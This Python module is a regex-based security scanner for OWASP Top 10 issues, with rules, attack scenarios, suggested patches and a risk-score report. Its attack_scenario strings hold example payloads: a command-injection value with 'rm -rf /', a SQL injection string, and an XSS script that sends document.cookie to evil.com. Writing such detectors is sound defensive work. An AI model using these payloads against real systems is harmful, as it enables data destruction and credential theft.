"""
Security Analyzer Module
Scans for OWASP Top 10 vulnerabilities, CVEs, and security anti-patterns
across multiple programming languages.
"""

import re
import os
from typing import List, Dict, Any


# OWASP Top 10 2021 categories
OWASP_CATEGORIES = {
    "A01": "Broken Access Control",
    "A02": "Cryptographic Failures",
    "A03": "Injection",
    "A04": "Insecure Design",
    "A05": "Security Misconfiguration",
    "A06": "Vulnerable Components",
    "A07": "Auth & Session Failures",
    "A08": "Software Integrity Failures",
    "A09": "Logging & Monitoring Failures",
    "A10": "SSRF"
}


SECURITY_RULES = {
    "python": [
        {
            "pattern": r"pickle\.loads?\s*\(",
            "owasp": "A08",
            "cwe": "CWE-502",
            "severity": "critical",
            "title": "Insecure Deserialization (pickle)",
            "description": "pickle.load() executes arbitrary Python code embedded in the data",
            "attack_scenario": "Attacker sends malicious pickle payload → Remote Code Execution (RCE)",
            "patch": "Use json.loads() for data serialization:\nimport json\ndata = json.loads(user_input)\n# Or use cryptographically signed pickles with hmac verification"
        },
        {
            "pattern": r"subprocess\.(call|run|Popen)\s*\([^)]*shell\s*=\s*True",
            "owasp": "A03",
            "cwe": "CWE-78",
            "severity": "critical",
            "title": "OS Command Injection (shell=True)",
            "description": "shell=True passes command to shell; user input in command = RCE",
            "attack_scenario": "User input 'filename; rm -rf /' executes destructive commands",
            "patch": "Use list form without shell=True:\nsubprocess.run(['command', arg1, arg2], shell=False)"
        },
        {
            "pattern": r"cursor\.execute\s*\([^)]*%\s*[^)]+\)|cursor\.execute\s*\([^)]*f['\"]",
            "owasp": "A03",
            "cwe": "CWE-89",
            "severity": "critical",
            "title": "SQL Injection via String Formatting",
            "description": "Building SQL queries with string formatting allows SQL injection",
            "attack_scenario": "Input: ' OR '1'='1 → Bypasses authentication, dumps database",
            "patch": "Use parameterized queries:\ncursor.execute('SELECT * FROM users WHERE id = ?', (user_id,))"
        },
        {
            "pattern": r"hashlib\.md5\s*\(|hashlib\.sha1\s*\(",
            "owasp": "A02",
            "cwe": "CWE-327",
            "severity": "high",
            "title": "Weak Cryptographic Hash (MD5/SHA1)",
            "description": "MD5 and SHA1 are cryptographically broken - collision attacks exist",
            "attack_scenario": "Password database leaked → Crackable in minutes with rainbow tables",
            "patch": "Use bcrypt for passwords, SHA-256+ for checksums:\nimport bcrypt\nhashed = bcrypt.hashpw(password.encode(), bcrypt.gensalt())\n# Or: hashlib.sha256(data).hexdigest()"
        },
        {
            "pattern": r"ssl\._create_unverified_context|verify\s*=\s*False",
            "owasp": "A07",
            "cwe": "CWE-295",
            "severity": "high",
            "title": "SSL Certificate Verification Disabled",
            "description": "Disabling SSL verification enables Man-in-the-Middle attacks",
            "attack_scenario": "Attacker intercepts HTTPS traffic, reads/modifies sensitive data",
            "patch": "Always verify SSL certificates:\nrequests.get(url, verify='/path/to/cert.pem')\n# Or fix the certificate issue properly"
        },
        {
            "pattern": r"random\.random\s*\(\s*\)|random\.randint\s*\(",
            "owasp": "A02",
            "cwe": "CWE-330",
            "severity": "medium",
            "title": "Weak Random Number Generator for Security",
            "description": "random module is not cryptographically secure and is predictable",
            "attack_scenario": "Session tokens generated with random() can be predicted by attacker",
            "patch": "Use secrets module for security-sensitive randomness:\nimport secrets\ntoken = secrets.token_hex(32)  # Cryptographically secure"
        },
        {
            "pattern": r"flask\.debug\s*=\s*True|app\.run\s*\([^)]*debug\s*=\s*True",
            "owasp": "A05",
            "cwe": "CWE-215",
            "severity": "high",
            "title": "Flask Debug Mode in Production",
            "description": "Debug mode exposes interactive debugger with code execution capability",
            "attack_scenario": "Attacker accesses /debug endpoint → Full server code execution",
            "patch": "Disable debug in production:\napp.run(debug=os.getenv('FLASK_DEBUG', 'false').lower() == 'true')"
        },
        {
            "pattern": r"yaml\.load\s*\([^)]+\)(?!\s*,\s*Loader)",
            "owasp": "A08",
            "cwe": "CWE-502",
            "severity": "critical",
            "title": "Insecure YAML Deserialization",
            "description": "yaml.load() without safe Loader executes arbitrary Python objects",
            "attack_scenario": "Malicious YAML payload → Remote Code Execution",
            "patch": "Always use safe loader:\nyaml.safe_load(stream)  # or\nyaml.load(stream, Loader=yaml.SafeLoader)"
        },
        {
            "pattern": r"\.format\s*\([^)]*request\.|f['\"].*\{.*request\.",
            "owasp": "A03",
            "cwe": "CWE-134",
            "severity": "high",
            "title": "Format String Injection via Request Data",
            "description": "User-controlled format strings can expose memory or cause crashes",
            "attack_scenario": "Input: '{obj.__class__.__bases__}' → Exposes internal objects",
            "patch": "Never use user input in format strings:\n# Use explicit formatting with sanitized values only"
        },
        {
            "pattern": r"SECRET_KEY\s*=\s*['\"][^'\"]{1,20}['\"]",
            "owasp": "A02",
            "cwe": "CWE-321",
            "severity": "high",
            "title": "Weak or Hardcoded Secret Key",
            "description": "Short or hardcoded secret keys can be brute-forced",
            "attack_scenario": "Attacker forges session cookies, impersonates any user",
            "patch": "Use a long random secret from environment:\nSECRET_KEY = os.environ.get('SECRET_KEY', secrets.token_hex(64))"
        },
    ],
    "javascript": [
        {
            "pattern": r"innerHTML\s*=\s*[^'\"`][^;]+",
            "owasp": "A03",
            "cwe": "CWE-79",
            "severity": "critical",
            "title": "Cross-Site Scripting (XSS) via innerHTML",
            "description": "Directly assigning to innerHTML can execute malicious scripts",
            "attack_scenario": "Input: <script>fetch('evil.com?c='+document.cookie)</script>",
            "patch": "Use textContent for text, or DOMPurify to sanitize HTML:\nelement.textContent = userInput;\n// Or: element.innerHTML = DOMPurify.sanitize(userInput);"
        },
        {
            "pattern": r"localStorage\.setItem\s*\([^)]*token|sessionStorage\.setItem\s*\([^)]*token",
            "owasp": "A07",
            "cwe": "CWE-922",
            "severity": "high",
            "title": "Sensitive Token in localStorage/sessionStorage",
            "description": "localStorage is accessible by any JS on the page - vulnerable to XSS",
            "attack_scenario": "XSS attack steals auth token from localStorage",
            "patch": "Store sensitive tokens in httpOnly cookies:\nSet-Cookie: token=...; HttpOnly; Secure; SameSite=Strict"
        },
        {
            "pattern": r"Math\.random\s*\(\s*\)",
            "owasp": "A02",
            "cwe": "CWE-330",
            "severity": "medium",
            "title": "Insecure Math.random() for Security Purposes",
            "description": "Math.random() is not cryptographically secure",
            "attack_scenario": "Predictable 'random' IDs or tokens can be guessed",
            "patch": "Use Web Crypto API:\nconst array = new Uint32Array(1);\ncrypto.getRandomValues(array);\nconst secureRandom = array[0];"
        },
        {
            "pattern": r"fetch\s*\([^)]+\)\s*(?!.*credentials|.*mode)",
            "owasp": "A05",
            "cwe": "CWE-346",
            "severity": "medium",
            "title": "Missing CORS configuration on fetch",
            "description": "Cross-origin requests without proper CORS may expose data",
            "attack_scenario": "Cross-site request forgery (CSRF) attacks",
            "patch": "Configure CORS credentials and mode explicitly:\nfetch(url, { credentials: 'same-origin', mode: 'cors' })"
        },
    ],
    "any": [
        {
            "pattern": r"password|passwd|pwd",
            "owasp": "A02",
            "cwe": "CWE-312",
            "severity": "medium",
            "title": "Potential Password Logging",
            "description": "Password-related values may be logged or exposed",
            "attack_scenario": "Log files or error messages expose credentials",
            "patch": "Ensure passwords are never logged. Mask in logs:\nlogger.debug('Auth attempt for user: %s', username)  # Never log password"
        },
    ]
}


def analyze_security(code: str, filename: str, language: str) -> List[Dict[str, Any]]:
    """Perform comprehensive security analysis on code"""
    issues = []
    lines = code.split('\n')
    fname = os.path.basename(filename)

    # Language-specific rules
    rules = SECURITY_RULES.get(language, [])

    for rule in rules:
        pattern = rule["pattern"]
        for i, line in enumerate(lines, 1):
            if re.search(pattern, line, re.IGNORECASE):
                issues.append({
                    "file": fname,
                    "line": i,
                    "type": "SecurityVulnerability",
                    "severity": rule["severity"],
                    "owasp": f'{rule["owasp"]} - {OWASP_CATEGORIES.get(rule["owasp"], "")}',
                    "cwe": rule["cwe"],
                    "title": rule["title"],
                    "description": rule["description"],
                    "attack_scenario": rule["attack_scenario"],
                    "patch": rule["patch"],
                    "code_snippet": line.strip()
                })

    # Universal security checks
    general_rules = SECURITY_RULES.get("any", [])
    for rule in general_rules:
        pattern = rule["pattern"]
        for i, line in enumerate(lines, 1):
            # More specific: look for password in print/log statements
            if re.search(pattern, line, re.IGNORECASE):
                if re.search(r'print|log|echo|console\.log|System\.out', line, re.IGNORECASE):
                    issues.append({
                        "file": fname,
                        "line": i,
                        "type": "SecurityVulnerability",
                        "severity": rule["severity"],
                        "owasp": f'{rule["owasp"]} - {OWASP_CATEGORIES.get(rule["owasp"], "")}',
                        "cwe": rule["cwe"],
                        "title": rule["title"],
                        "description": rule["description"],
                        "attack_scenario": rule["attack_scenario"],
                        "patch": rule["patch"],
                        "code_snippet": line.strip()
                    })

    # Check for missing input validation
    if language == "python":
        if re.search(r'input\s*\(', code):
            for i, line in enumerate(lines, 1):
                if re.search(r'input\s*\(', line):
                    # Check if there's validation nearby
                    context = '\n'.join(lines[i:min(len(lines), i+5)])
                    if not re.search(r'int\s*\(|float\s*\(|isinstance|try:', context):
                        issues.append({
                            "file": fname,
                            "line": i,
                            "type": "SecurityVulnerability",
                            "severity": "medium",
                            "owasp": "A03 - Injection",
                            "cwe": "CWE-20",
                            "title": "Unvalidated User Input",
                            "description": "User input used without type validation",
                            "attack_scenario": "Invalid input may cause crashes or unexpected behavior",
                            "patch": "Validate input:\ntry:\n    value = int(input('Enter number: '))\nexcept ValueError:\n    print('Invalid input')",
                            "code_snippet": line.strip()
                        })

    return issues


def generate_security_report(all_issues: List[Dict]) -> Dict[str, Any]:
    """Generate a summary security report with risk score"""
    severity_weights = {"critical": 10, "high": 7, "medium": 4, "low": 1}
    total_score = sum(severity_weights.get(issue.get("severity", "low"), 0) for issue in all_issues)

    owasp_breakdown = {}
    for issue in all_issues:
        owasp = issue.get("owasp", "Unknown")
        owasp_breakdown[owasp] = owasp_breakdown.get(owasp, 0) + 1

    risk_level = "CRITICAL" if total_score > 30 else "HIGH" if total_score > 15 else "MEDIUM" if total_score > 5 else "LOW"

    return {
        "total_vulnerabilities": len(all_issues),
        "risk_score": min(total_score, 100),
        "risk_level": risk_level,
        "owasp_breakdown": owasp_breakdown,
        "critical_count": sum(1 for i in all_issues if i.get("severity") == "critical"),
        "high_count": sum(1 for i in all_issues if i.get("severity") == "high"),
        "medium_count": sum(1 for i 
            in all_issues if i.get("severity") == "medium"),
    }
